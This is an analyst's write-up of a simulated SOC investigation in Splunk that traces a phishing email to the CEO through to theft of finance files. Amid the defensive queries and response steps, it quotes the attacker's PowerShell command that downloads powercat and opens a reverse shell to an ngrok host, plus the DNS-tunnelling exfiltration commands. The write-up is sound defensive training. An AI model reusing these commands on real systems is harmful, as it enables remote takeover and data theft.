# Phishing Investigation: From One Email to a Data Breach

**SOC Analyst simulation | Splunk SIEM | Alert triage, incident investigation and case reporting**

In this simulation I worked as a Tier 1 SOC Analyst at a fictional online hat retailer. Alerts arrived in a live queue, and I triaged each one in Splunk to decide whether it was a **true positive** (a real threat) or a **false positive** (normal activity that set off a rule). For each alert I wrote a case report and decided whether it needed **escalating**.

What started as a single suspicious email to the CEO turned out to be a full attack. Within about 25 minutes the attacker went from that email to stealing confidential financial files from a company file server. This write-up walks through how I found that out: the searches I ran, why I ran them, and what each one showed.

---

## TL;DR

| | |
|---|---|
| **Entry point** | Phishing email to the CEO with a fake "overdue invoice" zip attachment |
| **What happened** | The CEO opened a shortcut file disguised as a PDF. It launched PowerShell, which gave the attacker remote control of his computer |
| **Attacker actions** | Reconnaissance → mapped the finance file share → copied its files → zipped them → sent them out hidden inside DNS lookups |
| **Data lost** | `ClientPortfolioSummary.xlsx`, `InvestorPresentation2023.pptx` and the rest of the `SSF-FinancialRecords` share |
| **Verdict** | True Positive, escalated as a confirmed data breach |
| **Tools** | Splunk (Sysmon and email logs), a threat intelligence lookup tool, the company employee directory |

---

## My Triage Approach

For every alert I asked the same questions:

1. **Who and where?** Which user and which computer is involved? I used the company directory to match each hostname to an employee, so I could tell, for example, that `win-3450` was the **CEO's** laptop.
2. **Is this normal?** Is this something a business normally does, or something an attacker would do?
3. **What happened before and after?** One event rarely tells the whole story, so I searched Splunk for activity around the same time on the same machine.
4. **Decide and document.** True or false positive, escalate or not, and what the company should do next.

---

## Step 1: Separating Noise from Real Threats

Most of the early alerts were **false positives**, and recognising them quickly was part of the job.

**Spam emails flagged for "unusual domain"**: The detection rule flagged any email from domains like `.me` or `.online`. The SOC lead had even noted that the rule "still needs fine-tuning." These emails were joke spam ("Hat Enhancement Pills") with **no attachment and no link**, so nothing could be clicked or run. I searched Splunk for each sender domain to confirm no one had replied, then closed them as false positives.

![Spam email alert](images/17-fp-spam-email.png)

**Windows system processes flagged as "suspicious parent-child"**: Several alerts were for built-in Windows processes such as `taskhostw.exe KEYROAMING` (credential roaming), `rdpclip.exe` (Remote Desktop clipboard) and `WUDFHost.exe` (device drivers). For each one I checked three things:
- **Is the parent process the right one?** `WUDFHost.exe` is normally started by `services.exe`.
- **Is it running from the right folder?** These run from `C:\Windows\System32\`, not a Temp or Downloads folder.
- **Did anything suspicious run afterwards on that machine?**

![WUDFHost false positive alert](images/15-fp-wudfhost-alert.png)

```spl
index=* "win-3455" event.code=1
| table _time process.parent.name process.name process.command_line
| sort _time
```
*Why:* This lists every process started on the host (Sysmon event 1), so I could confirm nothing unusual came before or after the alert.

![Splunk showing only normal processes](images/16-fp-wudfhost-splunk.png)

Everything checked out as normal Windows behaviour. **Closed as false positive. I recommended tuning the rule to exclude these known-good process pairs.**

---

## Step 2: The Real Phishing Email

Then this alert came in:

| Field | Value |
|---|---|
| **Sender** | `john@hatmakereurope.xyz` |
| **Recipient** | `michael.ascot@tryhatme.com` (**the CEO**) |
| **Subject** | FINAL NOTICE: Overdue Payment - Account Suspension Imminent |
| **Attachment** | `ImportantInvoice-Febrary.zip` |
| **Content** | "Your account will be suspended today… Legal action will commence… Open the attached invoice immediately." |

This one was different from the spam:
- **A high-value target:** the CEO
- **Pressure tactics:** urgency, fear and threats of legal action
- **An attachment:** a zip file, a common way to slip malware past email filters
- **A misspelling:** "Febrary"
- **An unfamiliar domain** with a cheap `.xyz` ending

First I checked whether anyone else had received it:

```spl
index=* "hatmakereurope.xyz"
| table _time sender recipient subject attachment direction
| sort _time
```
*Why:* Phishing campaigns often go to many people. Knowing every recipient tells you how many machines to check.

![Only the CEO received the email](images/01-phishing-email-recipients.png)

Only the CEO received it. Next I looked at what was running on his computer:

```spl
index=* "win-3450" event.code=1
| table _time process.parent.name process.name process.command_line
| sort _time
```

![Initial processes on the CEO's machine](images/02-ceo-host-processes-initial.png)

At that point there was nothing suspicious, only Internet Explorer clearing its history and a Remote Desktop clipboard process. The domain also came back **clean** in threat intelligence, which is common for newly registered phishing domains that no one has reported yet.

**Verdict: True Positive.** The email was clearly malicious. I didn't escalate it at this stage because there was no evidence the attachment had been opened. I noted that the CEO's machine should be watched closely.

> **Lesson learned:** My first searches used `host="win-3450"` and returned **zero results**. Zero events from a Windows machine is almost impossible, so I treated it as a problem with my search, not as proof that nothing had happened. The logs stored the hostname in a field called `host.name`. Searching for the plain value `"win-3450"` fixed it. **An empty result should make you question the query before you trust it.**

---

## Step 3: The Alert That Changed Everything

About 20 minutes later, this alert fired on the **CEO's machine**:

![PowerView alert](images/03-alert-powerview.png)

PowerShell had created **`PowerView.ps1`** in the CEO's Downloads folder. PowerView is a well-known **attacker reconnaissance tool**. It maps out users, admins, groups and computers in a company network so an attacker can plan their next move. A CEO has no reason to have it.

This strongly suggested the phishing attachment *had* been opened after all. To understand what happened, I needed the full story.

### 3a. What did this PowerShell process do?

```spl
index=* "win-3450" event.code=1 (process.pid=9060 OR process.parent.pid=9060)
| table _time process.parent.name process.name process.pid process.command_line
| sort _time
```
*Why:* Following the process ID (PID) from the alert shows every command that PowerShell session ran.

![Discovery commands run by PowerShell](images/04-powershell-child-processes.png)

The session ran `systeminfo`, `whoami`, `whoami /priv`, `net user` and `net localgroup`. This is a classic attacker checklist: *What machine am I on? Who am I? What privileges do I have? What other accounts exist?*

### 3b. Building the full timeline

```spl
index=* "win-3450" earliest="12/08/2026:00:40:00"
| table _time event.code process.parent.name process.name process.command_line file.path
| sort _time
```
*Why:* Pulling **every** event on the CEO's machine since the phishing email arrived lets me rebuild the attack step by step.

**The CEO opened the email, then the attachment.** Outlook opened the message, saved `ImportantInvoice-Febrary.zip`, and then Explorer opened **`invoice.pdf.lnk`** from inside the zip. The file *looks* like a PDF, but `.lnk` means it's a Windows shortcut, and shortcuts can run commands.

![Email opened and .lnk file executed](images/05-timeline-email-opened-lnk.png)

**One second later, the shortcut launched PowerShell:**

![Powercat reverse shell](images/06-timeline-powercat-reverse-shell.png)

```powershell
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1');
powercat -c 2.tcp.ngrok.io -p 19282 -e powershell"
```

In plain terms, this command:
1. **Downloads** a hacking tool called *powercat* from GitHub and runs it straight from memory (`IEX`).
2. **Connects out** to the attacker at `2.tcp.ngrok.io` on port `19282`.
3. **Hands the attacker a PowerShell prompt** on the CEO's computer (`-e powershell`). This is called a **reverse shell**.

I confirmed the outbound connections with DNS logs:

```spl
index=* "win-3450" (event.code=3 OR event.code=22)
| table _time process.name destination.ip destination.port dns.question.name
| sort _time
```

![DNS queries to GitHub and ngrok](images/07-dns-queries.png)

---

## Step 4: Following the Attacker Through the Network

The rest of the timeline showed exactly what the attacker did with that access:

![Discovery, share mapping and Robocopy](images/08-timeline-discovery-share-robocopy.png)

**1. Mapped the company's finance file share** as drive `Z:`:

```
net.exe use Z: \\FILESRV-01\SSF-FinancialRecords
```
![Network drive mapped alert](images/09-alert-net-use-map.png)

**2. Copied everything from it** into a staging folder named `exfiltration` using Robocopy. The working directory was `Z:\` (the finance share), and `/E` copies every subfolder:

```
Robocopy.exe . C:\Users\michael.ascot\downloads\exfiltration /E
```
![Robocopy alert](images/10-alert-robocopy.png)

Files copied included **`ClientPortfolioSummary.xlsx`** and **`InvestorPresentation2023.pptx`**.

**3. Disconnected the drive** to remove traces of the access:

```
net.exe use Z: /delete
```
![Network drive disconnected alert](images/11-alert-net-use-delete.png)

**4. Zipped the stolen files** into `exfil8me.zip`.

---

## Step 5: Data Exfiltration Hidden in DNS

The final stage set off a burst of **high-severity** alerts:

![High severity alerts in the queue](images/13-alert-queue-high-severity.png)

Each one was `nslookup.exe` looking up a strange domain:

```
nslookup.exe UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io
nslookup.exe 8AAAAbAAAAQ2xpZW50UG9ydGZvbGlv.haz4rdw4re.io
nslookup.exe AFBLAwQUAAAACAC9oC5XHhlO5R8AAA.haz4rdw4re.io
...
```

![nslookup DNS exfiltration in the timeline](images/12-timeline-dns-exfiltration.png)

This is **DNS tunneling**. The attacker broke the zip file into small base64-encoded pieces and placed each piece in a DNS lookup to a domain they control. DNS traffic is rarely blocked, so data can leave the network this way without setting off firewalls.

I proved it by decoding the chunks:
- `UEsDB…` is the base64 form of **`PK`**, the signature at the start of every zip file. **The data being sent was a zip archive.**
- `…Q2xpZW50UG9ydGZvbGlv` decodes to **`ClientPortfolio`**, a filename inside the stolen archive.

![nslookup alert showing the zip header chunk](images/14-alert-nslookup-zip-header.png)

All ten alerts came from the same attacker PowerShell process (PID 3728) on the CEO's machine. **Classified as True Positive and escalated as a confirmed data breach.**

---

## Full Attack Timeline

| Time (UTC) | Event | Attack Stage | MITRE ATT&CK |
|---|---|---|---|
| 00:42:38 | Phishing email with `ImportantInvoice-Febrary.zip` delivered to the CEO | Initial Access | T1566.001 Spearphishing Attachment |
| 00:52:42 | CEO opens the email in Outlook | | |
| 01:02:56 | CEO opens `invoice.pdf.lnk` from the zip | Execution | T1204.002 User Execution: Malicious File |
| 01:02:57 | PowerShell downloads powercat and opens a reverse shell to `2.tcp.ngrok.io:19282` | Command & Control | T1059.001 PowerShell, T1105 Ingress Tool Transfer |
| 01:03:13 to 01:03:42 | `systeminfo`, `whoami /priv`, `net user`, `net localgroup` | Discovery | T1082, T1033, T1087 |
| 01:04:08 | `PowerView.ps1` dropped in Downloads | Discovery | T1069 Permission Groups Discovery |
| 01:06:03 | Finance share `\\FILESRV-01\SSF-FinancialRecords` mapped as `Z:` | Lateral Movement | T1021.002 SMB/Windows Admin Shares |
| 01:06:50 | Robocopy copies the share into `Downloads\exfiltration` | Collection | T1039 Data from Network Shared Drive |
| 01:07:01 | `net use Z: /delete` | Defense Evasion | T1070.005 Network Share Connection Removal |
| 01:07:19 | Files compressed into `exfil8me.zip` | Collection | T1560 Archive Collected Data |
| 01:07:48 to 01:08:04 | Zip sent out in base64 chunks via `nslookup` to `haz4rdw4re.io` | Exfiltration | T1048 Exfiltration Over Alternative Protocol (DNS) |

---

## Indicators of Compromise (IOCs)

| Type | Indicator |
|---|---|
| Sender email | `john@hatmakereurope.xyz` |
| Phishing domain | `hatmakereurope.xyz` |
| Attachment | `ImportantInvoice-Febrary.zip` → `invoice.pdf.lnk` |
| Tool download URL | `raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1` |
| C2 / reverse shell | `2.tcp.ngrok.io:19282` |
| Attacker tool | `PowerView.ps1` |
| Staging | `C:\Users\michael.ascot\Downloads\exfiltration\`, `exfil8me.zip` |
| Exfiltration domain | `haz4rdw4re.io` |
| Compromised host / user | `win-3450` / Michael Ascot (CEO) |
| Accessed share | `\\FILESRV-01\SSF-FinancialRecords` |

---

## Recommended Response

**Contain**
- Isolate `win-3450` from the network immediately.
- Block `hatmakereurope.xyz`, `2.tcp.ngrok.io` and `haz4rdw4re.io` at the email gateway, firewall and DNS.
- Reset the CEO's credentials and end all of his active sessions.

**Investigate**
- Search every host's DNS logs for queries to `haz4rdw4re.io` and `ngrok.io`.
- Review access logs and permissions on `FILESRV-01\SSF-FinancialRecords` to list exactly what was taken.

**Recover and improve**
- Reimage `win-3450` after forensic collection.
- Start the data breach response process, because client financial data left the network.
- Block `.lnk` files inside zip attachments at the email gateway.
- Alert on `nslookup.exe` started by PowerShell, and on unusually long or high-volume DNS subdomains.
- Run phishing awareness training, especially for executives.
- Tune the noisy detection rules (unusual top-level domain, known Windows parent-child pairs) so analysts can focus on real threats.

---

## Key Takeaways

- **A low-severity alert can be the start of a breach.** The phishing email was rated "Low." Only by tying it to later activity on the same machine did the full picture appear.
- **Link alerts together.** Matching hostnames to employees and following process IDs turned 15+ separate alerts into one clear story.
- **Question empty results.** A search that returns nothing may be a bad search.
- **Knowing what's normal makes the abnormal stand out.** Recognising legitimate Windows processes quickly left more time for the real threat.
- **Attackers use ordinary tools.** `net.exe`, `Robocopy` and `nslookup` are all built into Windows. What made them malicious was their **context**: who started them, from where, and what came before and after.
